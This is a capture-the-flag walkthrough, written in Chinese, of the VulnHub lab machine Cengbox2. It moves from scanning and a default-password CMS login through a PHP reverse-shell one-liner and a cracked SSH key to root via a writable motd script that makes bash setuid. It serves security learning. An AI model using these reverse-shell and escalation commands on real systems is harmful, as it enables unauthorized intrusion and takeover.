---
date: 2023-07-25T12:37:14+08:00
title : 'VulnHub-Cengbox2'
categories:
  - Target Machine
tags:
  - vulnhub
---

```text
nmap -sT -sC -sV -O -A 192.168.0.103 -o nmap_details.txt
Starting Nmap 7.93 ( https://nmap.org ) at 2023-07-24 23:54 EDT
Nmap scan report for 192.168.0.103 (192.168.0.103)
Host is up (0.00059s latency).
Not shown: 997 closed tcp ports (conn-refused)
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.3
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_-rw-r--r--    1 0        0             209 May 23  2020 note.txt
| ftp-syst:
|   STAT:
| FTP server status:
|      Connected to ::ffff:192.168.0.110
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      At session startup, client count was 3
|      vsFTPd 3.0.3 - secure, fast, stable
|_End of status
22/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.7 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   2048 c4999de0bc073c4f53e5bc273580e49e (RSA)
|   256 fe60a11090988eb082023b40bcdf66f1 (ECDSA)
|_  256 3ac3a0e7bd20ca1e71d43c1223af6ac3 (ED25519)
80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-server-header: Apache/2.4.18 (Ubuntu)
|_http-title: Site Maintenance
MAC Address: 08:00:27:01:7E:DC (Oracle VirtualBox virtual NIC)
Device type: general purpose
Running: Linux 3.X|4.X
OS CPE: cpe:/o:linux:linux_kernel:3 cpe:/o:linux:linux_kernel:4
OS details: Linux 3.2 - 4.9
Network Distance: 1 hop
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel
```

ftp anonymous登录后get note.txt

```text
#cat note.txt
Hey Kevin,
I just set up your panel and used default password. Please change them before any hack.

I try to move site to new domain which name is ceng-company.vm and also I created a new area for you.

Aaron

#vim /etc/hosts
```

追加 192.168.0.103     ceng-company.vm

```text
#source /etc/hosts 更新配置

#wfuzz -H 'HOST:FUZZ.ceng-company.vm' -u 'http://192.168.0.103' -w /usr/share/wordlists/amass/subdomains-top1mil-110000.txt
```

发现word几乎都为76

```text
# wfuzz -H 'HOST:FUZZ.ceng-company.vm' -u 'http://192.168.0.103' -w /usr/share/wordlists/amass/subdomains-top1mil-110000.txt --hw 76

=====================================================================
ID           Response   Lines    Word       Chars       Payload
=====================================================================

000000024:   403        11 L     32 W       296 Ch      "admin - admin"
```

修改/etc/hosts 文件

```text
192.168.0.103     ceng-company.vm  admin.ceng-company.vm

gobuster -u http://admin.ceng-company.vm
```

扫描到/admin

访问http://admin.ceng-company.vm/gila/admin

```text
username:Kevin@ceng-company.vm
password:admin
```

成功登录后台

在page页面修改index.html的内容为反弹shell

获得www-data权限初始shell

```text
sudo -l
Matching Defaults entries for www-data on cengbox:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User www-data may run the following commands on cengbox:
    (swartz) NOPASSWD: /home/swartz/runphp.sh

sudo -u swartz ./runphp.sh
```

启动权限为swartz的php命令行

```text
php > $sock=fsockopen("192.168.56.102",4242);exec("/bin/sh -i <&3 >&3 2>&3");
```

nc监听获得用户swartz的shell

```text
swartz@cengbox:/home/mitnick$ ls -liah
total 48K
414532 drwxr-x--- 4 mitnick developers 4.0K May 25  2020 .
390272 drwxr-xr-x 4 root    root       4.0K May 23  2020 ..
407565 -rw------- 1 mitnick mitnick       1 May 26  2020 .bash_history
402634 -rw-r--r-- 1 mitnick mitnick     220 May 23  2020 .bash_logout
402595 -rw-r--r-- 1 mitnick mitnick    3.7K May 23  2020 .bashrc
414533 drwx------ 2 mitnick mitnick    4.0K May 23  2020 .cache
407529 -rw------- 1 mitnick mitnick     505 May 23  2020 .mysql_history
407543 -rw------- 1 mitnick mitnick       1 May 26  2020 .php_history
390954 -rw-r--r-- 1 mitnick mitnick     655 May 23  2020 .profile
403733 drwxr-x--- 2 mitnick developers 4.0K May 25  2020 .ssh
407544 -rw------- 1 mitnick mitnick       1 May 26  2020 .viminfo
391963 -rw------- 1 mitnick mitnick      33 May 23  2020 user.txt
```

发现.ssh文件

进入后发现id_rsa

下载到本地

```text
ssh2john id_rsa > hash
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

进行破译

得到id_rsa 的key为：legend

```text
ssh mitnick@192.168.56.102 -i id_rsa
```

登录成功

通过pspy64

检测到

```text
2023/07/24 23:55:01 CMD: UID=0     PID=2233   | /bin/cp /var/update-motd.d/00-header /var/update-motd.d/10-help-text /var/update-motd.d/90-updates-available /var/update-motd.d/91-release-upgrade /var/update-motd.d/99-esm /etc/update-motd.d/
```

发现/etc/update-motd.d/为developers组可写

写入

```text
chmod u+s /bin/bash
```

exit推出ssh等待一会后重新连接，发现交互提示改变为：

```text
-bash-4.3$
```

直接运行/bin/bash -p

获得root级shell

```text
bash-4.3# cat root.txt
  _____ ______             ____            ___
 / ____|  ____|           |  _ \          |__ \
| |    | |__   _ __   __ _| |_) | _____  __  ) |
| |    |  __| | '_ \ / _` |  _ < / _ \ \/ / / /
| |____| |____| | | | (_| | |_) | (_) >  < / /_
 \_____|______|_| |_|\__, |____/ \___/_/\_\____|
                      __/ |
                     |___/

I would be grateful for your any feedback. Feel free to contact me on Twitter @arslanblcn_

de89782fe4e8bf2198a022ae7f50613e
```
